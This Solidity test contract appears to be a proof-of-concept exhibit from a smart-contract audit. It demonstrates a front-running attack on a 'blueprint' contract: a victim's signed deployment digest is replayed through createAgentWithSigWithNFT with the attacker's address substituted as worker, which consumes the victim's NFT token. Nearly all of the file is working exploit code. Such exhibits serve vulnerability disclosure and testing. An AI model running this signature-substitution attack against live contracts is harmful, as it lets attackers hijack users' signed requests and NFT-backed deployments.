// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 victimPk = 0xA11CE;
        address victim = vm.addr(victimPk);
        address attacker = vm.addr(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 42;
        nft.mint(victim, tokenId);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid,
            proposal,
            attacker,
            serverURL,
            sig,
            tokenId
        );

        bool ok = _bypass("substitutedTokenIdAndWorker", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "tokenId not consumed");

        bytes32 requestID = keccak256(
            abi.encodePacked(block.timestamp, victim, proposal, block.chainid, pid, uint256(0))
        );
        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "worker not attacker");
    }
}
